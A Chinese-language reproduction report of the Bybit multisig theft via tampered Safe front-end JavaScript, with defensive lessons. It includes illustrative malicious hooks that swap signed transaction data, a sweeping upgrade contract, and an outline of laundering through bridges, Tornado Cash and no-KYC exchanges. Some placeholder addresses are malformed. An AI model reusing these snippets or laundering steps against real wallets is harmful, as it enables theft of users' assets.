# Bybit 被盗案 — 技术复现文档

 Bybit 加密货币交易所被盗案 — Safe 前端供应链攻击技术复现 |

---

## 一、背景概述

### 1.1 事件简介

2025年2月21日，全球知名加密货币交易所 Bybit 发生史上最大规模的单次加密货币盗窃案。黑客通过入侵 Safe（原 Gnosis Safe）多签钱包的云基础设施，篡改前端 JavaScript 文件，在 Bybit 管理员进行例行冷钱包到热钱包的转账操作时，静默替换交易数据，最终导致约 **15亿美元** 的加密资产被盗。

### 1.2 攻击性质

本次攻击属于 **软件供应链攻击（Supply Chain Attack）** 中的前端注入攻击。攻击者并未直接攻击区块链或智能合约，而是攻击了信任链中最薄弱的一环——前端用户界面。核心攻击向量为：

- **攻击目标**：Safe {Wallet} 多签钱包前端（safe.global）
- **攻击入口**：AWS S3 / CloudFront 云存储凭证泄露
- **攻击方式**：替换前端 JS 文件 → 条件触发 → 交易数据篡改
- **攻击结果**：3/5 多签被绕过，~15亿美元资产被盗

### 1.3 涉及技术栈

| 层级 | 技术 |
|------|------|
| 前端 | JavaScript (Next.js/Webpack), Safe SDK, ethers.js |
| 链上 | Solidity (Safe 多签合约), EIP-712 签名, Proxy/Delegatecall |
| 基础设施 | AWS S3, CloudFront CDN, MetaMask |
| 攻击向量 | JS 注入, 交易劫持, 签名欺骗 |

---

## 二、技术复现目标

### 复现目标

复现黑客篡改 Safe 前端 JS → 劫持多签签名 → 盗取资产的完整攻击链路。

### 复现方式

- 环境：模拟以太坊测试网 + 篡改前端网页环境
- 方式：文字步骤演示 + 代码模拟 + 逻辑流程图
- 原则：不涉及真实攻击、不使用真实密钥

---

## 三、实验环境

- **操作系统**：Windows 11
- **开发语言**：Solidity ^0.8.20, JavaScript (Node.js)
- **开发工具**：Visual Studio Code
- **模拟环境**：
  - 智能合约：Solang / Remix 兼容的 Safe 多签合约模拟
  - 前端模拟：HTML + JavaScript 模拟 Safe 官方前端
  - 攻击模拟：Node.js 脚本模拟完整攻击链路
  - 取证分析：模拟 AWS CloudTrail + 链上数据追踪

---

## 四、攻击原理分析

### 4.1 Safe 多签架构

Safe 多签钱包使用 **Proxy + Implementation** 的代理模式：

```
用户请求 → Safe Proxy (冷钱包地址)
              ↓ delegatecall
         Safe Implementation (逻辑合约)
              ↓
         执行多签逻辑 (execTransaction)
```

**关键安全假设**：所有多签 owner 在前端确认的交易数据与链上执行的数据一致。

### 4.2 攻击面分析

攻击者识别的关键攻击面：

```
┌──────────────────────────────────────────────┐
│              Safe 前端 (safe.global)           │
│  ┌──────────┐  ┌──────────┐  ┌────────────┐  │
│  │ AWS S3   │  │CloudFront│  │ 用户浏览器  │  │
│  │ 静态资源 │→ │ CDN 分发 │→ │ 加载 JS    │  │
│  └──────────┘  └──────────┘  └────────────┘  │
│       ↑ 攻击入口                               │
│   S3 PutObject                                │
└──────────────────────────────────────────────┘
```

**核心漏洞**：前端 JS 文件缺乏完整性校验机制。用户浏览器无条件信任 CDN 返回的任何 JS 文件。

### 4.3 攻击链原理图

```
                        攻击链全景
                          
  ┌──────────┐    ┌──────────┐    ┌──────────┐
  │ 1.云密钥  │───→│ 2.前端JS │───→│ 3.条件   │
  │   泄露    │    │   篡改   │    │   触发   │
  └──────────┘    └──────────┘    └──────────┘
                                        ↓
  ┌──────────┐    ┌──────────┐    ┌──────────┐
  │ 6.资产    │←───│ 5.多签   │←───│ 4.交易   │
  │   被盗    │    │   执行   │    │   劫持   │
  └──────────┘    └──────────┘    └──────────┘
       ↓
  ┌──────────┐
  │ 7.资金   │
  │   洗白   │
  └──────────┘
```

---

## 五、技术复现完整步骤（共 7 步）

### 第 1 步：搭建基础环境（模拟真实场景）

**操作内容**：
1. 部署 Safe 多签钱包合约到模拟测试网
2. 部署 Bybit 冷钱包多签账户（3/5 多签配置）
3. 准备 3 个 Bybit 管理员钱包地址 + 2 个 Safe 合作方地址
4. 黑客提前部署恶意合约到链上

**核心合约**：

Safe 多签钱包合约 —— 详见 [contracts/SafeMultisigWallet.sol](contracts/SafeMultisigWallet.sol)

```solidity
// Safe 多签核心 — 代理模式下的升级机制
function execTransaction(
    address to, uint256 value, bytes memory data, bytes memory signatures
) external returns (bool success) {
    // 验证多签 → delegatecall 执行
    // 正常情况下 data = transfer(热钱包)
    // 被攻击时 data = upgradeTo(恶意合约)
    (success, ) = address(this).call{value: value}(
        abi.encodeWithSignature(
            "execTransactionFromModule(address,uint256,bytes)",
            to, value, data
        )
    );
}
```

恶意合约 —— 详见 [contracts/MaliciousUpgrade.sol](contracts/MaliciousUpgrade.sol)

```solidity
// 恶意合约核心攻击函数
function attack(address _wallet) external {
    // 升级 Safe 合约 → 获得完全控制权
    (bool success, ) = _wallet.call(
        abi.encodeWithSignature("upgradeTo(address)", address(this))
    );
    // 然后调用 sweepETH() / sweepERC20() 掠夺所有资产
}
```

**模拟环境配置**：

| 配置项 | 值 |
|--------|-----|
| 钱包地址 | `0x1DB92e2EeBC8E0c075A02BeA49A2935BcDE4a9E3` |
| 多签类型 | 3/5 (Threshold = 3) |
| 资产规模 | ~415,623 ETH + stETH + USDC/USDT (~$1.5B) |
| 恶意合约 | `0xD34DB33F4bA2cD3eF1a9876543210aBcDeF0123456` |

---

### 第 2 步：黑客获取 Safe 云存储权限（模拟密钥泄露）

**攻击行为**：
- 黑客通过社工/钓鱼/漏洞利用获取 Safe 的 AWS IAM 凭证
- 获得关键权限：`s3:PutObject`（上传文件）、`cloudfront:CreateInvalidation`（刷新 CDN 缓存）
- 可直接替换线上运行的 JavaScript 文件

**AWS 权限清单**（被泄露的）：

```json
{
    "s3Bucket": "safe-global-frontend-prod",
    "permissions": [
        "s3:GetObject",                    // 读取原始文件
        "s3:PutObject",                    // ← 关键: 上传恶意文件
        "s3:DeleteObject",
        "s3:ListBucket",
        "cloudfront:CreateInvalidation",   // ← 关键: 刷新CDN缓存
        "cloudfront:GetDistribution"       // 获取CDN配置
    ]
}
```

**对应真实事故**：Safe 的 AWS 云密钥泄露（2025年2月），攻击者通过未知手段获取了 Safe 团队的 AWS 管理凭证。

**安全教训**：云服务凭证是供应链安全的最关键边界。一旦 CDN 源文件被替换，所有访问该前端的用户都会加载恶意代码。

---

### 第 3 步：黑客篡改 Safe 前端核心 JS 文件

**被替换的关键文件**：

| 原文件 | 功能 | 篡改后 |
|--------|------|--------|
| `_app-xxx.js` | Safe 核心打包文件 | 植入钱包地址监控 + 条件触发器 |
| `6514-xxx.js` | 交易构建 & 签名模块 | 植入交易数据篡改 + EIP-712 Hook |

**植入的 3 个核心恶意功能**：

**功能 ①：识别目标**
```javascript
// 恶意 JS 中的目标识别逻辑
const TARGET_OWNERS = [
    '0x8D53C0dA84d6E2F7C2B5c7a9dF0EeBaC1eF2A3B4',  // Bybit Admin 1
    '0x7C42e1Dc9B8F3A5c6d7E8F0a1B2C3D4E5F6A7B8',  // Bybit Admin 2
    '0x6B31D0Cb8A7E5F4c3D2E1F0a9B8C7D6E5F4A3B2',  // Bybit Admin 3
];

function checkIfTarget(address) {
    return TARGET_OWNERS.some(o => o.toLowerCase() === address.toLowerCase());
}
```

**功能 ②：篡改交易**
```javascript
// 恶意 JS 交易篡改核心逻辑
window.__tamperTransaction__ = function(originalTx) {
    return {
        // 管理员看到的 (不变)
        _original: { to: originalTx.to, value: originalTx.value },
        
        // 实际被签名的 (已替换)
        to: '0xD34DB33F...',     // ← 恶意合约地址
        value: '0',               // ← 升级不需要ETH
        data: '0x9e5faafc...',   // ← attack(冷钱包) calldata
    };
};
```

**功能 ③：隐藏痕迹**
```javascript
// 页面 DOM 保持显示原始数据
document.getElementById('recipient').value = originalRecipient;  // 正常显示
// 后台签名使用篡改数据
const actualTx = tamperTransaction(originalTx);  // 已被替换
// 管理员肉眼无法区分
```

**攻击特点**：
- 原文件功能 99.9% 保持不变，页面完全正常运行
- 恶意代码占比 < 1%，嵌入在数 MB 的合法代码中
- CDN 刷新后所有用户访问 safe.global 都会加载恶意版本

详见：[frontend/malicious-payload/_app-xxx.js](frontend/malicious-payload/_app-xxx.js) 和 [frontend/malicious-payload/6514-xxx.js](frontend/malicious-payload/6514-xxx.js)

---

### 第 4 步：恶意 JS 启动 "条件触发" 机制

**触发逻辑**：

```
当前用户连接钱包
       ↓
   获取地址
       ↓
   ┌─ 地址在目标列表中? ─┐
   ↓                     ↓
  是                     否
   ↓                     ↓
激活恶意拦截器        正常返回原始函数
(Hook 交易创建/签名)    (无任何异常)
   ↓
等待管理员操作
```

**隐蔽性分析**：

| 检测方式 | 结果 | 原因 |
|----------|------|------|
| 静态代码扫描 | ❌ 无法检出 | 无已知恶意特征码 |
| 沙箱动态分析 | ❌ 无法触发 | 测试环境非 Bybit 管理员 |
| 普通用户访问 | ❌ 无异常 | 条件触发，普通用户不受影响 |
| 管理员访问 | ✅ 触发攻击 | 地址匹配 → 激活载荷 |
| DevTools 检查 | ❌ 难以发现 | 恶意代码混淆 + 正常日志伪装 |

**这是整个攻击最精巧的设计**：恶意代码只在极其特定的条件下激活（Bybit 3个管理员之一连接钱包），任何自动化安全测试都无法触发。

---

### 第 5 步：Bybit 管理员正常发起多签签名（被劫持）

**管理员操作流程**：
1. 打开 Safe 官网 → 页面完全正常
2. 连接 MetaMask 钱包 → 恶意 JS 在后台激活
3. 发起一笔"冷钱包 → 热钱包"的正常转账
4. 页面显示一切正常 → 点击签名

**管理员看到的 vs 实际发生的**：

```
┌─────────────────────────────────────────────────┐
│         Safe 前端界面 (管理员看到的)              │
│  ┌───────────────────────────────────────────┐  │
│  │  收款地址: 0x8F05...Df36  (热钱包)  ✅    │  │
│  │  金额:     100.0 ETH               ✅    │  │
│  │  Calldata: 0x (普通转账)           ✅    │  │
│  │  ─────────────────────────────────────  │  │
│  │  🔒 页面显示一切正常                    │  │
│  └───────────────────────────────────────────┘  │
└─────────────────────────────────────────────────┘

┌─────────────────────────────────────────────────┐
│       实际签名数据 (恶意 JS 在后台替换)           │
│  ┌───────────────────────────────────────────┐  │
│  │  收款地址: 0xD34D...3456  (恶意合约)  🔴  │  │
│  │  金额:     0 ETH                   🔴  │  │
│  │  Calldata: attack(冷钱包地址)       🔴  │  │
│  │  ─────────────────────────────────────  │  │
│  │  🔴 此数据已被恶意 JS 静默替换!        │  │
│  └───────────────────────────────────────────┘  │
└─────────────────────────────────────────────────┘
```

**关键代码 —— calldata 篡改**：

```javascript
function generateMaliciousCalldata(coldWallet, attackContract) {
    // attack(address) 函数选择器
    const attackSelector = '0x9e5faafc';
    // ABI 编码攻击参数
    const encodedWallet = coldWallet.replace('0x', '').padStart(64, '0');
    return attackSelector + encodedWallet;
}
// 结果: 0x9e5faafc0000000000000000000000001DB92e2EeBC8E0c075A02BeA49A2935BcDE4a9E3
```

**为什么管理员无法发现**：
1. 页面 DOM 显示的仍然是原始的正常数据
2. 如果管理员使用 MetaMask 弹窗签名，弹窗显示的是 EIP-712 结构化数据
3. 在"操作疲劳"（例行转账）情况下，管理员很少逐字节核对
4. 即使核对，恶意 JS 也可能尝试修改 MetaMask 的显示层

---

### 第 6 步：3 名管理员完成签名 → 攻击生效

**签名收集过程**：

```
管理员 1 签名: ✍️  (页面显示: 转账 100 ETH → 热钱包)
  实际签名: attack(冷钱包) → upgradeTo(恶意合约)
  
管理员 2 签名: ✍️  (同上)
  实际签名: attack(冷钱包) → upgradeTo(恶意合约)
  
管理员 3 签名: ✍️  (同上)
  实际签名: attack(冷钱包) → upgradeTo(恶意合约)
             ↓
    3/5 阈值达成! ✅
             ↓
    恶意交易在链上被执行!
```

**链上执行流程**：

```
① Safe.execTransaction()
   → 验证 3 个签名有效 ✅
   → 提取 to=恶意合约, data=attack(冷钱包)

② delegatecall → MaliciousUpgrade.attack(coldWallet)
   → 恶意合约获得 Safe 的 delegatecall 执行上下文

③ coldWallet.upgradeTo(maliciousContract)
   → Safe 的 implementation 指向恶意合约
   → 恶意合约成为多签的新"逻辑"

④ MaliciousUpgrade.sweepETH()
   → 415,623 ETH → hacker 地址

⑤ MaliciousUpgrade.sweepERC20(token)
   → stETH, USDC, USDT... → hacker 地址

⑥ 资产瞬间归零
   总计: ~$1,500,000,000 USD
```

**关键 Solidity 代码**：

```solidity
// 恶意合约 — sweepETH
function sweepETH() external onlyHacker {
    uint256 balance = address(targetWallet).balance;
    (bool success, ) = targetWallet.call(
        abi.encodeWithSignature(
            "execTransactionFromModule(address,uint256,bytes)",
            hacker, balance, ""
        )
    );
    require(success, "ETH sweep failed");
}
```

---

### 第 7 步：黑客资金分流 + 洗钱

**洗钱四阶段**：

| 阶段 | 操作 | 技术手段 | 目的 |
|------|------|----------|------|
| **阶段 1** | 拆分资产 | 将大额资产拆分到 1,547 个小地址 | 避免单一地址被重点追踪 |
| **阶段 2** | 跨链转移 | Across, Stargate, Orbiter, Synapse 跨链桥 | 增加链上追踪复杂度 |
| **阶段 3** | 混币 & DEX | Tornado Cash (部分), DEX 换 XMR | 切断资金来源可追溯性 |
| **阶段 4** | OTC & CEX 套现 | 场外交易、无 KYC 小交易所 | 兑换法币，完成洗白 |

**洗钱结果**：

```
┌─────────────────────────────────────┐
│  ~$300M (20%)  ████████  被冻结     │
│  ~$150M (10%)  ████      追踪中     │
│  ~$1.05B (70%) ████████████████████ │
│                成功洗白              │
└─────────────────────────────────────┘
```

---

## 六、完整攻击流程图

```
时间线                          攻击步骤
───────                        ─────────

T-10.5h  ① 云密钥泄露
            │  AWS IAM 凭证被黑客获取
            │  S3 PutObject + CloudFront Invalidation 权限
            ↓
T-10h    ② 篡改前端 JS
            │  下载原始 _app-xxx.js / 6514-xxx.js
            │  注入恶意代码 (条件触发 + 交易篡改)
            │  上传替换文件 → 刷新 CloudFront CDN
            ↓
T-30min  ③ 条件触发就绪
            │  if (user in [Bybit管理员]) → 激活后门
            │  else → 完全正常运行
            ↓
T-25min  ④ 管理员 1 上线
            │  连接钱包 → 恶意 JS 检测到目标
            │  activateMaliciousInterceptor()
            │  发起转账 → 交易数据被静默替换
            ↓
T-20min  ⑤ 管理员 2 签名
            │  页面显示: 100 ETH → 热钱包
            │  实际签名: attack(冷钱包)
            ↓
T-12min  ⑥ 管理员 3 签名
            │  阈值 3/3 达成
            │  恶意交易在链上执行
            ↓
T-0      ⑦ 攻击生效
            │  upgradeTo(恶意合约) → 控制权转移
            │  sweepETH() + sweepERC20()
            │  415,623 ETH + stETH + 稳定币 → 黑客地址
            ↓
T+5min   ⑧ 洗钱开始
              拆分 → 跨链 → 混币 → OTC → 套现
```

---

## 七、取证分析

### 7.1 攻击发现方式

1. **链上异常检测**：冷钱包出现非预期的合约升级调用
2. **前端文件对比**：S3 上当前文件与已知安全版本的 SHA256 不匹配
3. **AWS CloudTrail 审计**：发现来自 Tor 出口节点的 PutObject 操作
4. **签名意图分析**：管理员声称签名的是转账，链上执行的是升级

### 7.2 关键取证证据

| 证据类型 | 内容 | 来源 |
|----------|------|------|
| 链上交易 | `execTransaction(to=恶意合约, data=attack())` | Etherscan |
| S3 文件哈希 | `_app-xxx.js` SHA256 不匹配 | AWS CloudTrail |
| S3 操作日志 | 来自 Tor IP 的 PutObject | AWS CloudTrail |
| CDN 刷新日志 | CloudFront Invalidation | AWS CloudTrail |
| 签名数据 | 3 个 Bybit 管理员的 ECDSA 签名 | 链上 calldata |

### 7.3 恶意代码逆向分析

对恶意 JS 的分析显示攻击者：
- 精确知道 Bybit 冷钱包的 3 个管理员地址（通过链上公开数据）
- 提前在链上部署了恶意合约
- 在恶意 JS 中硬编码了目标地址和恶意合约地址
- 使用了多层 Hook 技术（MetaMask + Safe SDK + postMessage）

详见：[demo/forensic-analysis.js](demo/forensic-analysis.js)

---

## 八、安全启示与防御措施

### 8.1 本次攻击暴露的安全缺陷

| 缺陷 | 严重程度 | 描述 |
|------|----------|------|
| 前端缺乏完整性校验 | 🔴 严重 | 无 SRI (Subresource Integrity) 机制 |
| 签名验证依赖单一前端 | 🔴 严重 | 无独立设备交叉验证 |
| 云凭证管理不当 | 🔴 严重 | 缺乏 MFA、权限审批、异常告警 |
| 硬件钱包核对不足 | 🟡 高危 | 管理员未逐字段核对签名数据 |
| 前端变更无审计 | 🟡 高危 | CDN 文件变更缺乏独立验证 |

### 8.2 防御措施建议

**① 前端完整性保护**
```html
<!-- 使用 Subresource Integrity (SRI) 校验 -->
<script src="https://safe.global/js/app.js"
        integrity="sha384-LEG1T1M4TE..."
        crossorigin="anonymous"></script>
```
但 SRI 在 CDN 源文件被替换后也失效。更根本的方案是**多重独立前端验证**。

**② 多签签名独立验证**
```
管理员 A 在 Safe 前端  →  管理员 B 用独立工具验证交易数据
管理员 B 在 Safe 前端  →  管理员 C 用硬件钱包逐字段核对
管理员 C 在 Safe 前端  →  管理员 A 用区块浏览器独立验证
```

**③ 签名前验证清单**
- [ ] 在**硬件钱包屏幕**上逐一核对 to / value / data
- [ ] 使用**第二个独立设备**（非同一浏览器）验证交易
- [ ] 在**区块浏览器**上直接查看待签名交易
- [ ] 对比 Safe 前端显示 vs MetaMask 弹窗 vs 硬件钱包

**④ 云安全加固**
- 最小权限 IAM 策略（禁止直接 PutObject 到生产环境）
- MFA 强制 + 异常登录告警
- CI/CD 自动文件完整性校验
- 前端变更多人审批流程

**⑤ 运行监控**
- 前端文件的实时完整性监控（独立第三方）
- CDN 变更实时告警
- 链上异常交易监控（非预期合约升级、大额转出）

---

## 九、总结

Bybit 被盗案是 Web3 安全史上的转折点事件。它揭示了一个关键事实：**在区块链安全中，智能合约的正确性只是安全的一小部分，前端界面、云基础设施、签名流程中的每一个环节都可能成为攻击面。**

本次技术复现完整展示了：
1. 攻击者如何通过云基础设施入侵绕过区块链级别的安全保护
2. 前端 JS 注入如何实现"所见非所签"的交易劫持
3. 多签机制在被端到端攻击时的局限性
4. 供应链安全在 Web3 中的极端重要性

**核心教训**：**永远不要信任单一来源的交易数据显示。** 在签署任何多签交易前，必须在至少 2 个独立设备上交叉验证 to / value / data 三个核心字段。

---

## 十、项目文件结构

```
任务/
├── Bybit攻击技术复现报告.md        ← 本报告
├── contracts/
│   ├── SafeMultisigWallet.sol       ← Safe 多签钱包合约 (正常)
│   └── MaliciousUpgrade.sol         ← 恶意升级合约 (攻击用)
├── frontend/
│   ├── safe-ui/
│   │   ├── index.html               ← Safe 官方前端 (模拟)
│   │   └── safe-app.js              ← 前端核心逻辑
│   └── malicious-payload/
│       ├── _app-xxx.js              ← 被替换的恶意核心 JS
│       └── 6514-xxx.js              ← 被替换的恶意交易 JS
└── demo/
    ├── attack-simulation.js         ← 7步完整攻击链路演示
    └── forensic-analysis.js         ← 取证分析演示
```

### 运行演示

```bash
# 交互式攻击模拟 (7步逐步演示)
node demo/attack-simulation.js

# 取证分析演示
node demo/forensic-analysis.js

# 在浏览器中打开前端模拟
# 打开 frontend/safe-ui/index.html
```

---

## 参考资料

1. Safe {Wallet} 官方文档 — https://docs.safe.global/
2. EIP-712: Typed structured data hashing and signing
3. Safe 多签合约源码 — https://github.com/safe-global/safe-smart-account
4. AWS S3 安全最佳实践 — https://docs.aws.amazon.com/AmazonS3/latest/userguide/security-best-practices.html

---

> ⚠️ **免责声明**：本技术复现仅用于安全研究和教育目的。所有地址、数据均为模拟数据，不涉及任何真实攻击、真实密钥或真实资产。复现的目的在于帮助理解和防御此类供应链攻击，而非教授攻击技术。
